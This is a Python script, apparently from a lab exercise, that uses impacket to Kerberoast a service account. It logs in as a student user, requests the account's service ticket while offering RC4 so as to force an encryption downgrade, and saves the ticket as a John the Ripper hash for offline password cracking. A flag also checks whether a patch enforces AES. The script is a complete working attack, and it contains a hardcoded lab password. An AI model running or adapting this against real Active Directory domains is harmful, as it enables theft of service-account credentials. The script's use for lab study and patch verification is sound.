#!/usr/bin/env python3
"""Request svcflag's ticket directly over Kerberos and format it for John."""

import argparse
import os
from pathlib import Path
import socket
import sys

from pyasn1.codec.der import decoder

from impacket.krb5 import constants
from impacket.krb5.asn1 import TGS_REP
from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGT, getKerberosTGS
from impacket.krb5.types import Principal

REALM = os.environ.get("REALM", "LAB.TEST")
DC_NAME = os.environ.get("DC_NAME", "dc1.lab.test")
DC_IP = os.environ.get("DC_IP") or socket.gethostbyname(DC_NAME)
USER = os.environ.get("STUDENT", "student")
PASSWORD = os.environ.get("PASSWORD", "Student!Lab2022")
SERVICE_USER = "svcflag"
SPN = "HTTP/flag.lab.test"


def john_hash(tgs_rep, realm):
    ticket = decoder.decode(tgs_rep, asn1Spec=TGS_REP())[0]
    encrypted = ticket["ticket"]["enc-part"]
    etype = int(encrypted["etype"])
    ciphertext = encrypted["cipher"].asOctets()
    spn_field = f"{realm}/{SERVICE_USER}"

    if etype == constants.EncryptionTypes.rc4_hmac.value:
        # RC4-HMAC places its 16-byte HMAC before the encrypted data.
        return etype, (
            f"$krb5tgs$23$*{SERVICE_USER}${realm}${spn_field}*$"
            f"{ciphertext[:16].hex()}${ciphertext[16:].hex()}"
        )

    if etype in (
        constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value,
        constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value,
    ):
        # AES-SHA1 places its 12-byte HMAC at the end.
        return etype, (
            f"$krb5tgs${etype}${SERVICE_USER}${realm}$*{spn_field}*$"
            f"{ciphertext[-12:].hex()}${ciphertext[:-12].hex()}"
        )

    raise ValueError(f"Unsupported service ticket encryption type: {etype}")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--fixed",
        action="store_true",
        help="request AES only and require an AES service ticket",
    )
    args = parser.parse_args()

    print(f"[*] Realm: {REALM}; KDC: {DC_NAME} ({DC_IP}); user: {USER}")
    client = Principal(USER, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    tgt, cipher, _long_term_key, session_key = getKerberosTGT(
        clientName=client,
        password=PASSWORD,
        domain=REALM,
        lmhash=b"",
        nthash=b"",
        aesKey="",
        kdcHost=DC_IP,
        requestPAC=True,
        serverName=None,
    )
    print("[OK] Ordinary student TGT obtained; no LDAP query is required.")

    etypes = [
        constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value,
        constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value,
    ]
    if not args.fixed:
        etypes.insert(0, constants.EncryptionTypes.rc4_hmac.value)

    service = Principal(SPN, type=constants.PrincipalNameType.NT_SRV_INST.value)
    tgs, _tgs_cipher, _old_session_key, _service_session_key = getKerberosTGS(
        serverName=service,
        domain=REALM,
        kdcHost=DC_IP,
        tgt=tgt,
        cipher=cipher,
        sessionKey=session_key,
        etypes=etypes,
    )

    etype, entry = john_hash(tgs, REALM)
    if args.fixed and etype not in (17, 18):
        print(f"[ERROR] Expected AES after the patch, got etype {etype}.", file=sys.stderr)
        return 3
    if not args.fixed and etype != 23:
        print(f"[ERROR] Expected vulnerable RC4 downgrade, got etype {etype}.", file=sys.stderr)
        return 4

    output = Path("/artifacts/roast-fixed.txt" if args.fixed else "/artifacts/roast.txt")
    output.write_text(entry + "\n")

    if args.fixed:
        print(f"[PATCHED] The KDC returned AES service ticket etype {etype}.")
    else:
        print("[VULNERABLE] AES-only svcflag received an RC4-HMAC service ticket.")
    print(f"[*] Offline password-guessing material saved to {output}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KerberosError as exc:
        print(f"[ERROR] Kerberos request failed: {exc}", file=sys.stderr)
        sys.exit(1)
    except (OSError, ValueError) as exc:
        print(f"[ERROR] {exc}", file=sys.stderr)
        sys.exit(1)
